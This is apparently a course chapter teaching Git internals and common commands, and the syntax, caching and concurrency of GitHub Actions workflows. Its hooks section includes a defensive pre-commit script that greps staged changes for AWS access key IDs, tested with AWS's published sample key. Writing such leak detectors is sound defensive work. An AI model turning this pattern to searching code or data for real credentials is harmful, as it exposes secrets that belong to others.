# Day 13 — Git Internals and GitHub Actions

> Week 3 Day 18 covered merge vs rebase and branching models. **You scored 2/4 on Git despite professional experience — so today is the depth that explains *why* the commands behave as they do**, plus GitHub Actions properly.

---

## 1. Git's object model — this is what makes everything else obvious

### 1.1 The problem: commands without a model

You rebase your branch, push, and Git answers `rejected (non-fast-forward)`. You ran `reset --hard` on the wrong branch and two commits are gone. A colleague says "your branch has every commit twice". If you know Git as a list of commands, each of these is a new mystery. If you know the data structure under the commands, each is one sentence.

The data structure is small: a store of **objects** that never change, plus a few **names** that point into it. This section builds it by hand. All output below is real (Git 2.34). The author and the dates are fixed, so you get the same hashes if you copy the setup:

```bash
mkdir /tmp/gitlab13 && cd /tmp/gitlab13
export GIT_AUTHOR_NAME=Ana GIT_AUTHOR_EMAIL=ana@example.com
export GIT_COMMITTER_NAME=Ana GIT_COMMITTER_EMAIL=ana@example.com
export GIT_AUTHOR_DATE="2026-12-01T09:00:00+01:00" GIT_COMMITTER_DATE="2026-12-01T09:00:00+01:00"
git init -b main .
```

`git init` creates the directory `.git`. That directory **is** the repository. The files next to it are only a working copy.

### 1.2 Blob: content, named by its hash

```bash
echo "hello" | git hash-object -w --stdin
```

```text
ce013625030ba8dba906f756967f9e9ca394464a
```

`git hash-object` calculates the name that Git gives to some content. `--stdin` reads the content from the pipe, and `-w` also writes it into the store. The object is now a file:

```text
$ find .git/objects -type f
.git/objects/ce/013625030ba8dba906f756967f9e9ca394464a
```

The first two characters of the hash are a directory, the other 38 are the file name. `git cat-file` reads an object back: `-t` prints the type, `-p` prints the content.

```text
$ git cat-file -t ce01362
blob
$ git cat-file -p ce01362
hello
```

A **blob** is the content of one file. It has no name, no date, no permissions. (You can shorten a hash as long as it stays unique.)

Where does the hash come from? It is the SHA-1 of a short header plus the content. You can check without Git:

```text
$ printf 'blob 6\0hello\n' | sha1sum
ce013625030ba8dba906f756967f9e9ca394464a  -
```

This is called **content addressing**: the address of a piece of data is calculated from the data itself. Two consequences follow, and everything in this chapter uses them:

1. **The same content is stored once.** Ten identical files in a hundred commits are one blob.
2. **An object can't change.** Different content has a different hash, so it is a different object. "Editing" in Git always means creating something new.

**SHA-1 or SHA-256?** SHA-1 is broken as a cryptographic hash: researchers have built two different files with the same SHA-1. Git detects the known attack patterns, and it also supports SHA-256 repositories (`git init --object-format=sha256`). SHA-1 is still the default. The project plans SHA-256 as the default for new repositories in Git 3.0, which was not released as of December 2026.

### 1.3 Tree: a directory

A blob has no file name, so something else must hold the names. Create two files and commit them:

```bash
mkdir src
echo "# Fees" > README.md
echo "RATE = 15" > src/fees.py
git add .
git commit -m "Add fee rate"
git cat-file -p 'HEAD^{tree}'      # "the tree of the current commit"
git cat-file -p HEAD:src           # the object at path src in the current commit
```

```text
100644 blob a042df3864f48ce65a0fecc8d56fe9d6eec21f05	README.md
040000 tree 10e56fddfe39772b1537a9facd8042120412aeba	src

100644 blob 58b144381a22fc8c8b95e9d4edd3f19143d3434c	fees.py
```

A **tree** is one directory: a list of entries with mode, type, hash and name. A subdirectory is an entry that points to another tree. The mode is a small set: `100644` is a normal file, `100755` an executable one, `040000` a directory. Git does not store owners or full permissions.

Because a tree contains the hashes of its children, its own hash covers everything below it. If two trees have the same hash, the complete directories are identical, and Git can skip them without opening a file. This is why `git diff` between two commits of a huge repository is fast.

### 1.4 Commit: a tree plus history

```text
$ git cat-file -p HEAD
tree 76bb4a24a4ed8ca075d5ba19efe53892d2fb54e2
author Ana <ana@example.com> 1796112000 +0100
committer Ana <ana@example.com> 1796112000 +0100

Add fee rate
```

A **commit** is this short text and nothing more: the hash of one tree (the complete project at that moment), an author, a committer, a message, and zero or more parents. The first commit has no parent. The *author* wrote the change; the *committer* created this commit object. They differ after a rebase or a cherry-pick.

Now change one file and commit again:

```bash
export GIT_AUTHOR_DATE="2026-12-01T10:00:00+01:00" GIT_COMMITTER_DATE="2026-12-01T10:00:00+01:00"
echo "RATE = 16" > src/fees.py
git commit -am "Raise the rate"    # -a stages all changed tracked files first
git cat-file -p HEAD
git cat-file -p 'HEAD^{tree}'
```

```text
tree 49f4884478f27db479e55b8d6774748ca8bb3fab
parent 09e3b9b8097417ede16e521db4fb2df1538b2f7b
author Ana <ana@example.com> 1796115600 +0100
committer Ana <ana@example.com> 1796115600 +0100

Raise the rate

100644 blob a042df3864f48ce65a0fecc8d56fe9d6eec21f05	README.md
040000 tree 0fe38a978157a8aea16de13271f411c22bba521f	src
```

Compare this tree with the previous one. `README.md` has the **same** blob hash `a042df3`, so the new commit reuses the old object. Only what changed is new: one blob, the `src` tree and the root tree.

```text
commit 09e3b9b  ◀──────parent────── commit aeb5f6f
   │                                    │
   ▼                                    ▼
tree 76bb4a2                        tree 49f4884
   ├── README.md ──▶ blob a042df3 ◀──── README.md ──┤      shared, stored once
   └── src ──▶ tree 10e56fd             src ──▶ tree 0fe38a9
                  └── fees.py               └── fees.py
                       ▼                         ▼
                  blob 58b1443              blob 56efffc
                  "RATE = 15"               "RATE = 16"
```

Commits point to their parents, never to their children, and there can be no cycle, because a commit must exist before another one can contain its hash. Such a structure is a **DAG**, a directed acyclic graph.

### 1.5 Tag: a name with a message

The fourth object type is the annotated **tag**, used for releases:

```text
$ git tag -a v1.0 -m "First release"
$ git cat-file -p v1.0
object aeb5f6f3a7d9ac9f28dc27c690614afe45a70c2e
type commit
tag v1.0
tagger Ana <ana@example.com> 1796115600 +0100

First release
```

`git tag name` without `-a` creates a *lightweight* tag: no object, only a name for a commit. Use annotated tags for releases, because they record who and when, and can be signed.

| Object | Contains |
|---|---|
| **blob** | File contents (no name, no metadata) |
| **tree** | A directory: names → blobs/trees, with modes |
| **commit** | A tree + parent(s) + author + committer + message |
| **tag** | An annotated pointer to an object, usually a commit |

### 1.6 Branches and HEAD: names that move

Nobody wants to type `aeb5f6f3…`. A **ref** (reference) is a human name for a hash. A branch is a ref:

```text
$ cat .git/refs/heads/main
aeb5f6f3a7d9ac9f28dc27c690614afe45a70c2e
$ wc -c .git/refs/heads/main
41 .git/refs/heads/main
```

40 characters and a newline. That is the whole branch. Creating one writes a 41-byte file, so it costs the same in a repository with ten files or a million. (`git gc` may move many refs into one file, `.git/packed-refs`. The idea is the same.)

**`HEAD`** says where you are:

```text
$ cat .git/HEAD
ref: refs/heads/main
```

So `HEAD` normally points to a branch, and the branch points to a commit. `git commit` creates a commit whose parent is the current one, and then moves the branch to the new commit. `HEAD` follows, because it points to the branch.

**Detached HEAD** means that `HEAD` contains a commit hash directly:

```text
$ git checkout HEAD~1            # HEAD~1 = the parent of HEAD; HEAD~3 = three steps back
$ cat .git/HEAD
09e3b9b8097417ede16e521db4fb2df1538b2f7b
```

It is normal for looking at an old version, and CI systems use it all the time. The danger: if you commit here, no branch moves. When you switch away, no name points to your commit. Git warns you and prints the fix, `git branch <new-branch-name> <hash>`.

### 1.7 The index: the next commit, under construction

Git has three places for your files:

```text
working directory  ── git add ──▶  index (staging area)  ── git commit ──▶  repository
   files you edit                  .git/index: path → blob                  commits
```

The **index** is a list of paths and blob hashes. It is the tree of your next commit, before it becomes a commit:

```text
$ git ls-files --stage
100644 a042df3864f48ce65a0fecc8d56fe9d6eec21f05 0	README.md
100644 56efffc282079eefa96e55bbf348a0f795797147 0	src/fees.py
```

`git add` does two things: it writes the blob into the store, and it updates this list. So a file that you added is already saved, even without a commit (§2.2 uses this for a rescue). The `0` is the stage number; during a conflict you see 1, 2 and 3 instead (§2.5).

That explains the two forms of `git diff`: without options it compares working directory and index, with `--staged` it compares index and `HEAD`.

**Why have an index at all?** Because your working directory is often messier than your history should be. You fixed a rounding bug and, in the same file, renamed a variable. `git add -p` ("patch") shows each changed block and asks whether to stage it: `y` yes, `n` no, `s` split into smaller blocks, `q` quit. You make two clean commits out of one messy file, and a reviewer can read them.

### 1.8 Snapshots, diffs and packfiles

**Does Git store diffs?** The model stores snapshots: every commit points to a complete tree. A diff is calculated when you ask for one, by comparing two trees. That is why you can diff any two commits directly, and why switching branches doesn't replay history.

The obvious question is size. A 90 KB file with 5,000 numbers gets one more line. Is that 180 KB? At first, nearly: a new object is a zlib-compressed copy of the whole file. But from time to time Git runs `git gc` (garbage collection), which puts objects into one **packfile** and stores similar objects as differences:

```text
$ git gc
$ git verify-pack -v .git/objects/pack/*.idx      # hash, type, size, size in the pack, offset
cb203a38… blob   96359 45287 258
d510d256… blob   11 23 45637 1 cb203a38…
```

One version is stored completely (45,287 bytes). The other needs 23 bytes: "take that blob and change this". So Git does use deltas, but as compression on disk. No command that you type sees them. Git also chooses the base by similarity and size, not by date: here the *newer* version is the complete one.

### 1.9 What follows from the model

**Why does rebase change hashes?** The hash of a commit covers its text, and the text contains the parent's hash. Give a commit another parent and it is another commit. Its children contain *its* hash, so they change too, up to the tip of the branch. So "rewriting history" doesn't modify anything. It creates copies and moves the branch name.

```text
before     A ── B ── C          main
                 \
                  F1 ── F2      feature

git switch feature && git rebase main

after      A ── B ── C ── F1' ── F2'      feature moved here
                 \
                  F1 ── F2                old commits: no name, still in the store
```

**Why is rebasing a shared branch dangerous?** Your colleague's branch still contains F1 and F2. After your force-push, the server has F1' and F2'. The next `git pull` merges both lines, and every change is there twice. Hence the golden rule: **never rewrite commits that others may have based work on.** Both histories are shown step by step in `week3_infra/04_cicd.md` §4.

**What is a merge?** A commit with two parents. Git finds the **merge base**, the last common ancestor (`git merge-base main feature` prints it), and compares three versions of each file: base, ours, theirs. If only one side changed a part, that side wins. If both changed the same lines in different ways, it is a conflict, and a person must decide. This is a **three-way merge**. Without the base, Git could not know whether a line was added on one side or deleted on the other.

**What is a fast-forward?** If `main` is an ancestor of `feature`, there is nothing to combine. Git moves the name `main` forward and creates no commit. `git merge --no-ff` creates a merge commit anyway, so the history still shows that a branch existed.

### 1.10 The section in one minute

> 🎯 "Once you know Git stores snapshots rather than diffs, most of its behaviour stops being surprising.
>
> **A branch is a 41-byte file containing a commit hash.** That's why branching is instant and why creating a hundred branches costs nothing. **HEAD is a pointer to a branch** (or directly to a commit, which is detached HEAD).
>
> **Commits are immutable and identified by the hash of their content** — including the parent hash. So changing anything about a commit produces a *new* commit with a different hash, and every descendant's hash changes too. **That's why rebase 'rewrites history' — it doesn't modify commits, it creates new ones and moves the branch pointer.** And it's why rebasing shared branches is dangerous: everyone else still has the old commits, so their next pull produces duplicates.
>
> Diffs are computed on demand, not stored. Packfiles do use delta compression, but that's a storage optimisation, not the model."

**The three areas:** working directory → **staging area / index** → repository. *"The index is the thing people find confusing, and it's a proposed next commit that you build up incrementally. `git add -p` for partial staging is the feature that makes it worth understanding — you can commit one logical change out of a messy working tree."*

---

## 2. The commands that matter

The examples use a second scratch repository with four commits, each adding one line to `f.txt`. The `export` lines are the ones from §1.1 (first date).

```bash
mkdir /tmp/undo13 && cd /tmp/undo13 && git init -b main .
for i in 1 2 3 4; do echo "line $i" >> f.txt; git add f.txt; git commit -qm "c$i"; done
git log --oneline
```

```text
a7d4e59 c4
d8d6054 c3
1631990 c2
6048d45 c1
```

### 2.1 Undoing things — know which is safe

"Undo" can mean three different things: undo in the working directory, move my branch back, or cancel a commit that others already have. Each has its own command.

| Command | Effect | Safe on shared branches? |
|---|---|---|
| `git revert <sha>` | **New commit** that applies the opposite change | ✅ **Yes — the only safe option** |
| `git reset --soft <sha>` | Move branch; keep index + working tree | Local only |
| `git reset --mixed <sha>` | Move branch; reset index; keep working tree (**default**) | Local only |
| `git reset --hard <sha>` | Move branch; **discard everything** | ⚠️ Local only, destructive |
| `git restore <file>` | Discard working-tree changes to a file | Local, ⚠️ not recoverable |
| `git restore --staged <f>` | Unstage: copy the entry from `HEAD` back into the index | Local |

The three modes of `reset` are easy with the model of §1.7. All three move the branch name. The question is how many of the other two areas follow. After `git reset --<mode> HEAD~1` in the scratch repository:

| Mode | Branch | Index | Working file | `git status --short` | Typical use |
|---|---|---|---|---|---|
| `--soft` | c3 | still c4 | 4 lines | `M  f.txt` (staged) | Combine the last commits into one |
| `--mixed` | c3 | c3 | 4 lines | ` M f.txt` (not staged) | Split the last commit differently |
| `--hard` | c3 | c3 | **3 lines** | empty | Throw the work away |

In `git status --short`, the first column is the index and the second is the working directory.

**Why is `revert` the only safe one on a shared branch?** `reset` makes the branch forget commits that others still have, so you need a force-push, and their next push brings the commits back. `revert` only adds a commit. Everyone receives it with a normal pull:

```text
$ git revert --no-edit HEAD
[main c6088be] Revert "c4"
 1 file changed, 1 deletion(-)
```

⚠️ **Reverting a merge has a trap.** A merge commit has two parents, so "the opposite change" is ambiguous, and Git refuses: `is a merge but no -m option was given`. `git revert -m 1 <merge>` says "parent 1 is the main line, remove what the other side brought". Afterwards the commits of the feature are still ancestors of `main`, only their effect is gone. When the feature is repaired and you merge it again, Git answers `Already up to date.` You must first revert the revert. With "squash and merge" this problem doesn't exist, because the feature is one ordinary commit.

### 2.2 `git reflog` — the safety net nobody knows about

The commits that a `reset --hard` removes from the log are still objects in the store. They have only lost their name. Such objects are called **unreachable**. You need their hash, and Git has written it down: the **reflog** is a local list of every position that `HEAD` had.

```text
$ git reset --hard HEAD~3
HEAD is now at 6048d45 c1
$ git reflog
6048d45 HEAD@{0}: reset: moving to HEAD~3
a7d4e59 HEAD@{1}: commit: c4
…
$ git reset --hard 'HEAD@{1}'
HEAD is now at a7d4e59 c4
```

`HEAD@{1}` means "where `HEAD` was one move ago". The quotes protect the braces from some shells. The same works for a deleted branch:

```text
$ git branch -D feature
Deleted branch feature (was 97ded15).
$ git reflog
a7d4e59 HEAD@{0}: checkout: moving from feature to main
97ded15 HEAD@{1}: commit: feature work
$ git branch feature 97ded15
```

After a bad rebase, find the line before `rebase (start)`, or use `git reset --hard ORIG_HEAD`. `ORIG_HEAD` is a name that Git sets to the old position before a reset, merge or rebase.

**The limits.** Know them, because "recover from any mistake" is not quite true:

- The reflog is **local**. A fresh clone has none.
- Entries expire: 90 days for commits that are still reachable from the branch, **30 days for unreachable ones**. The second number is the one that matters after an accident. After that, `git gc` may delete the objects.
- **It knows only commits.** Work that you never staged is not in Git, and `reset --hard` or `restore` destroys it. (Your editor's local history may have it.)

A case in between: a file that was staged but never committed. `git add` wrote a blob, so it exists without any name:

```text
$ echo "precious" > p.txt; git add p.txt; git reset -q --hard
$ git fsck --lost-found
dangling blob fbbdf22a3483e250b1a1ffe75e0dab4e58d7af3c
$ git cat-file -p fbbdf22
precious
```

`git fsck` checks the object store; a *dangling* object is one that nothing points to.

> "`reflog` is the answer to almost every 'I destroyed my work' situation. Git rarely deletes anything immediately — commits become unreachable, not gone, and stay until garbage collection. So a bad `reset --hard`, a botched rebase, a deleted branch — all recoverable from reflog, if the work was committed. **It's the single most useful Git command most people don't know**, and I'd say it's what makes Git safe to experiment in."

### 2.3 Investigation

**`git bisect`: which commit broke it?** The history has 1,001 commits. The first one, tagged `v1.0`, was right; the last is wrong. Bisect is a binary search: test the middle, keep the half that contains the change. You could answer by hand (`git bisect good` / `git bisect bad`), but with a script it runs alone:

```bash
git bisect start HEAD v1.0               # first the bad commit, then the good one
git bisect run python3 ../check.py       # exit code 0 = good, 1–127 = bad, except 125 = can't test, skip
git bisect reset                         # go back to where you were
```

Real output from a repository with 1,001 commits, where commit 637 introduced a rounding error:

```text
running  'python3' '../check.py'
Bisecting: 249 revisions left to test after this (roughly 8 steps)
[fa3f67c…] change 751
…
9a6bd642f6a0edfa5094424ed993fbdd195f1ed6 is the first bad commit
    change 637
```

It ran the script **10 times**, because log₂ 1000 ≈ 10. The script lies one directory above the repository on purpose: a test inside it would change with each checkout. (Script and repository are in the lab, §4.3.) A test that already exists in all commits can be used directly: `git bisect run pytest tests/test_x.py`. Exit code 125 is for commits that don't build.

**`git log -S`: when did this string appear or disappear?** The nickname is *pickaxe*. It finds commits where the **number of occurrences** of a string changed. Take a file with three commits: add `process_payment`, change its body, rename it to `pay`:

```text
$ git log -S process_payment --oneline
e6972e8 Rename to pay
a364e2a Add process_payment
```

The middle commit is missing, because the string occurs once before and once after. `git log -G <regex>` finds commits whose *changed lines* match, so it also finds edits. Use `-S` for "who removed this function?", and `-G` for "who touched lines with this?".

**The history of lines.** `git blame file.py` prints, for each line, the last commit that changed it. The last change is often only a new indentation. Add `-w` (ignore whitespace) and `-C` (detect lines moved or copied from other files). `git log -L 40,60:src/service.py` shows every commit that changed lines 40 to 60, with the diffs. Prefer it if you need the reason for the code, not only the last editor.

**The shape of the history.** `git log --graph --oneline --all` draws all branches.

> "`git bisect run` is the one to mention — you give it a test command and it automatically finds the commit that introduced a failure in log₂(n) steps. A thousand-commit range is ten test runs. **It turns 'when did this break?' from an afternoon into a coffee break**, and most people bisect manually or not at all."

### 2.4 Rewriting

All of these create new commits (§1.9), so use them on commits that only you have.

- **`git commit --amend`** replaces the last commit, with the index as its content and, if you like, a new message. For "I forgot a file".
- **`git rebase -i HEAD~5`** opens a list of your last five commits. Change `pick` to `reword` (new message), `squash` (melt into the one above), `fixup` (the same, without its message), `edit` (stop here) or `drop`. Reorder lines to reorder commits.
- **`git commit --fixup <sha>`** followed later by `git rebase -i --autosquash main` puts a correction into the right commit automatically. Good for review comments.
- **`git cherry-pick <sha>`** copies one commit onto the current branch, for example a hotfix onto a release branch. The copy has a new hash.
- **`git rebase --onto <new base> <old base> <branch>`** moves a part of a branch.

`--onto` needs a picture. You started branch B from your branch A, because A was not merged yet. Now A is rejected, but B is still wanted. "Take the commits after A, up to B, and put them on `main`":

```text
before:   main ── A1 ── B1          A points to A1, B points to B1

git rebase --onto main A B

after:    main ── A1                A, abandoned
              \
               B1'                  B, without A1
```

The same command helps if A was squash-merged: B still contains A's original commits, and `--onto` drops them.

### 2.5 Conflicts, and `git rerere`

When both sides changed the same line, Git stops and writes both versions into the file:

```text
<<<<<<< HEAD
RATE = 16
=======
RATE = 14
>>>>>>> main
```

Above `=======` is the side you are on, below it the side you are merging. The index now holds three entries for the file: stage 1 is the base, 2 is ours, 3 is theirs. You edit the file, `git add` it (this means "resolved"), and run `git commit` or `git rebase --continue`. `--abort` instead of `--continue` returns to the state before.

Two tips. `git config --global merge.conflictStyle zdiff3` also shows the base version, and then you can see *what each side changed*, not only the results. And in a **rebase** the words are reversed: "ours" is the branch you rebase onto, and "theirs" is your own commit, because Git is standing on the new base and applying your commits.

**`git rerere`** means "reuse recorded resolution". On a branch that lives for weeks and is rebased often, you solve the same conflict again and again. Switch it on once with `git config --global rerere.enabled true`. Real output of a merge, undone and repeated:

```text
first time:   Recorded preimage for 'fees.py'
              Recorded resolution for 'fees.py'.
second time:  CONFLICT (content): Merge conflict in fees.py
              Resolved 'fees.py' using previous resolution.
```

Git still stops, so that you can check the result. If the recorded solution was wrong, `git rerere forget fees.py` deletes it.

### 2.6 Merge strategies

A **strategy** (`-s`) is the algorithm that combines two histories. An **option** (`-X`) adjusts it. They are often mixed up:

| | Meaning |
|---|---|
| `-s ort` | The default since Git 2.34. A three-way merge that also follows renames. It replaced `recursive`, which was slower |
| `-X ours` / `-X theirs` | Options of `ort`: merge normally, but where there is a **conflict**, take our / their version |
| `-s ours` | A different thing: create a merge commit but **ignore the other branch completely**. For "this branch is dealt with, never merge it". There is no `-s theirs` |
| `octopus` | Merges more than two branches at once, only without conflicts |

**Fast-forward vs `--no-ff`:** see §1.9. The second one always makes a merge commit, preserving the fact that a branch existed.

### 2.7 Worktrees: two branches at the same time

You are in the middle of a change, tests are half-written, and an urgent review comes in. `git stash` puts the uncommitted changes aside, but it also changes the files under your running server and tests, and stashes are easily forgotten. A **worktree** is a second working directory for the same repository:

```text
$ git worktree add ../hotfix -b hotfix main
Preparing worktree (new branch 'hotfix')
$ git worktree list
/tmp/undo13    c6088be [main]
/tmp/hotfix    c6088be [hotfix]
$ git worktree remove ../hotfix
```

Both directories share one object store, so it is instant and a commit made in one is visible in the other. Each has its own `HEAD` and index. A branch can be checked out in only one worktree at a time (`fatal: 'main' is already checked out at …`). Remember that ignored files such as `.venv` and `.env` are not there; run `uv sync` in the new directory.

It is also a clean way to let a coding agent work on a branch without touching your files.

### 2.8 Hooks: run a check before the commit exists

A **hook** is a script in `.git/hooks/` that Git runs at a certain moment. The file name decides when: `pre-commit` before a commit is created, `commit-msg` with the message, `pre-push` before a push. If the script exits with a status other than 0, Git stops.

```bash
cat > .git/hooks/pre-commit <<'HOOK'
#!/bin/sh
if git diff --cached | grep -E '^\+.*AKIA[0-9A-Z]{16}'; then
    echo "pre-commit: this looks like an AWS key. Commit stopped." >&2
    exit 1
fi
HOOK
chmod +x .git/hooks/pre-commit                  # a hook must be executable
echo 'KEY = "AKIAIOSFODNN7EXAMPLE"' > cfg.py    # the example key from the AWS documentation
git add cfg.py
git commit -m "Add config"
```

```text
+KEY = "AKIAIOSFODNN7EXAMPLE"
pre-commit: this looks like an AWS key. Commit stopped.
```

`git diff --cached` is the staged change, `^\+` selects added lines, and AWS access key IDs start with `AKIA` followed by 16 characters.

Two limits. Hooks are **not part of the repository**: a clone doesn't receive them, because a repository that could run code on your machine at clone time would be a security hole. And anyone can skip them with `git commit --no-verify`. So hooks are for fast feedback, and the same check must run in CI, which nobody can skip. The *pre-commit* framework solves the distribution problem: `tooling/13_toolchain.md` §2.

### 2.9 Other worth knowing

| Command | What it is for |
|---|---|
| `git stash push -m "text"`, `git stash pop` | Put uncommitted changes aside and bring them back. `-u` includes new files |
| `git submodule` | A pointer to one exact commit of another repository, in a subdirectory. Every clone needs `git submodule update --init`, which people forget |
| `git subtree` | Copies the other repository *into* yours. Cloning is simple; sending changes back is harder. For Python code a normal package is usually better than both |
| `git sparse-checkout set services/payments` | In a **monorepo** (many projects in one repository), check out only some directories |
| `git clone --filter=blob:none <url>` | "Partial clone": get commits and trees now, and blobs only when needed. Combines with sparse checkout |
| `git maintenance start` | Runs cleanup and pre-fetching in the background on a schedule. Helps in large repositories |
| `.gitattributes` | Per-path rules, versioned with the code: `* text=auto` stores line endings as LF, also for Windows users; `uv.lock linguist-generated=true` folds the file in GitHub diffs |

### 2.10 The section in one minute

`revert` adds the opposite commit and is the only undo for shared branches. `reset` moves the branch: soft keeps everything, mixed also resets the index, hard also resets the files. Committed work is recoverable with `reflog` for at least 30 days on your machine; uncommitted work is not. `bisect run` finds the first bad commit in log₂ n runs, `log -S` finds when a string came or went, `log -L` shows the history of lines. Rewrite only your own commits. `rerere` replays known conflict solutions, worktrees give you two branches at once, hooks give early feedback but don't replace CI.

---

## 3. GitHub Actions

`week3_infra/04_cicd.md` §2 builds a complete pipeline: tests, image, staging, production. This section doesn't repeat it. It explains the **language** (so that you can read and write any workflow) and the **security model** (so that you can answer the follow-up questions).

### 3.1 Structure and vocabulary

```text
Event (push, pull request, schedule, button)
 └── Workflow (.github/workflows/*.yml)
      └── Job (runs on a runner; jobs are parallel by default)
           └── Step (a shell command or an action)
```

- An **event** starts a workflow. A **workflow** is one YAML file in the repository.
- A **job** runs on a **runner**, a machine that GitHub creates for it and destroys afterwards (`ubuntu-latest` is a virtual machine image). Jobs run in parallel unless one `needs` another.
- A **step** is a shell command (`run:`) or an **action** (`uses:`), a packaged step from another repository. Steps of one job share the machine and its disk.
- A step fails if its exit code is not 0. The rest of the job is then skipped.

### 3.2 A production-grade workflow

This is a smaller sibling of the Week 3 pipeline: it tests with a matrix and a real PostgreSQL, caches explicitly, passes a file between jobs, and deploys without stored keys. The versions are the current major versions in December 2026.

```yaml
# .github/workflows/ci.yml
name: CI
on:
  pull_request:
  push:
    branches: [main]
  workflow_dispatch:                             # a "Run workflow" button
    inputs:
      deploy:
        description: Deploy after the tests
        type: boolean
        default: false

permissions:                                     # ← least privilege for every job
  contents: read

concurrency:                                     # ← cancel superseded PR runs, saves money
  group: ci-${{ github.event.pull_request.number || github.run_id }}
  cancel-in-progress: true

jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    strategy:
      fail-fast: false                           # ← see all failures, not only the first
      matrix:
        python: ["3.13", "3.14", "3.15"]
        include:
          - python: "3.14"
            coverage: true
    services:
      postgres:
        image: postgres:18
        env:
          POSTGRES_PASSWORD: test
        ports: ["5432:5432"]
        options: >-
          --health-cmd pg_isready --health-interval 5s --health-retries 10
    env:
      DATABASE_URL: postgresql://postgres:test@localhost:5432/postgres
      UV_CACHE_DIR: /tmp/uv-cache
    steps:
      - uses: actions/checkout@v7
      - uses: astral-sh/setup-uv@36300bab3f61b84e19f32b6bd26b7897f3c7e951 # v10.4.2
        with:
          python-version: ${{ matrix.python }}
          enable-cache: false                    # we cache by hand below, to see how it works
      - uses: actions/cache@v6
        id: uv-cache
        with:
          path: /tmp/uv-cache
          key: uv-${{ runner.os }}-py${{ matrix.python }}-${{ hashFiles('uv.lock') }}
          restore-keys: |
            uv-${{ runner.os }}-py${{ matrix.python }}-
      - run: uv sync --locked
      - run: uv run ruff check .
      - run: uv run mypy src/
      - name: Tests
        run: uv run pytest ${{ matrix.coverage && '--cov=src --cov-fail-under=80' || '' }}
      - name: Build the package
        if: matrix.coverage
        run: uv build
      - uses: actions/upload-artifact@v7
        if: matrix.coverage
        with:
          name: dist
          path: dist/

  deploy:
    needs: test
    if: >-
      github.ref == 'refs/heads/main' &&
      (github.event_name == 'push' || inputs.deploy)
    runs-on: ubuntu-latest
    timeout-minutes: 15
    environment: production                      # ← required reviewers = manual gate
    concurrency:
      group: deploy-production                   # ← one deployment at a time, never cancelled
    permissions:
      id-token: write                            # ← OIDC
      contents: read
    steps:
      - uses: actions/checkout@v7
      - uses: aws-actions/configure-aws-credentials@v6
        with:
          role-to-assume: arn:aws:iam::123456789012:role/gha-deploy
          aws-region: eu-central-2               # ← NO long-lived AWS keys anywhere
      - run: ./deploy.sh production "$GITHUB_SHA"
```

`deploy.sh` is your own script; a complete one for ECS is in `week3_infra/04_cicd.md` §2.9.

### 3.3 Expressions, contexts and variables

`${{ … }}` is an **expression**. GitHub evaluates it and puts the result into the text **before** the shell sees the command. The values come from **contexts**, objects that GitHub fills in:

| Context | Contains | Example |
|---|---|---|
| `github` | The event, the repository, the commit | `github.ref` is `refs/heads/main`, `github.sha` is the commit |
| `matrix` | The current combination | `matrix.python` |
| `env`, `vars` | Variables from the file / from the repository settings | `vars.AWS_REGION` |
| `secrets` | Encrypted values from the settings; masked in logs | `secrets.SENTRY_TOKEN` |
| `steps` | Results of earlier steps **in the same job**, by `id` | `steps.uv-cache.outputs.cache-hit` |
| `needs` | Results and outputs of the jobs in `needs` | `needs.test.result` |
| `inputs` | The values of a manual start or a reusable workflow | `inputs.deploy` |

Expressions know `==`, `&&`, `||`, `!` and a few functions such as `hashFiles()`. There is no "if-else", so people write `condition && 'a' || 'b'`, as in the pytest line.

The runner also sets normal shell variables, for example `$GITHUB_SHA`. In shell scripts prefer them; §3.8 shows why `${{ }}` inside `run:` can be a security hole.

**`if:`** decides whether a step or job runs. The default is `success()`: only if everything before succeeded. `if: ${{ !cancelled() }}` also runs after a failure, which is right for uploading test reports.

**Passing values.** A step writes `name=value` into the file `$GITHUB_OUTPUT`, and later steps read `steps.<id>.outputs.name`. A step that writes to `$GITHUB_ENV` sets an environment variable for the following steps. Between jobs you must declare the output, because the machines are different:

```yaml
jobs:
  version:
    runs-on: ubuntu-latest
    outputs:
      tag: ${{ steps.calc.outputs.tag }}
    steps:
      - id: calc
        run: echo "tag=${GITHUB_SHA::7}" >> "$GITHUB_OUTPUT"
  show:
    needs: version
    runs-on: ubuntu-latest
    steps:
      - run: echo "building ${{ needs.version.outputs.tag }}"
```

`${GITHUB_SHA::7}` is Bash for "the first seven characters".

### 3.4 Matrix, services, manual start

**`matrix`** creates one job per combination. Two lists, `python: [3 values]` and `os: [2 values]`, give six jobs. `exclude` removes combinations. `include` adds a combination or, as here, adds an extra key to a matching one: only the 3.14 job has `coverage: true`, so coverage and the package are produced once and not three times. Quote the versions: YAML reads an unquoted `3.10` as the number 3.1.

**`services`** starts containers next to the job. `options` are Docker flags for a health check, and GitHub waits until it passes. Without it, the tests may start before PostgreSQL accepts connections, and fail at random.

**`workflow_dispatch`** adds a button (and `gh workflow run`) with typed inputs. Typical uses: redeploy an old version, start a database job by hand.

### 3.5 Caches, and how a cache key works

Every runner starts empty, so each run downloads all dependencies again. `actions/cache` saves a directory at the end of a job and restores it at the start of a later one. The key decides which one:

1. **Exact match of `key`** → a hit. The directory is restored, and nothing is saved at the end.
2. **No exact match** → the newest cache whose key *starts with* one of the `restore-keys` is restored. It is old but useful: if one of 80 packages changed, 79 are there.
3. After a miss, the job saves the directory under the new `key`, if it succeeds.

**A cache is never updated.** An existing key can't be overwritten. So the key must change exactly when the content should change, and that is the hash of the **lock file**: `hashFiles('uv.lock')`. The two classic mistakes:

- The key contains something that changes every time, such as `github.sha` or a date. It never hits, and each run pays for an upload.
- The key contains nothing that changes, such as `uv-linux`. It always hits, with content from last year.

Further rules: a branch can read its own caches and those of the default branch, but not those of a sibling branch. Entries unused for 7 days are deleted, and a repository has 10 GB by default. A cache is only for speed: the job must work without it. Never put secrets into one, because anybody who can open a pull request can read it.

Most of the time you don't write this step. `setup-uv` and `setup-python` have it built in. The explicit form is here because "why does your cache never hit?" is a real problem.

### 3.6 Jobs don't share a filesystem

A file from job `test` doesn't exist in job `deploy`. To pass one, upload it as an **artifact** and download it in the other job with `actions/download-artifact`. Artifacts belong to one run and are kept for a limited time (90 days by default). Cache: "saves time, may be missing". Artifact: "a result, must be there".

### 3.7 Concurrency

At most one run per `group` is active. With `cancel-in-progress: true`, a new run stops the old one. For pull requests this is what you want: if you push twice in a minute, the first result interests nobody.

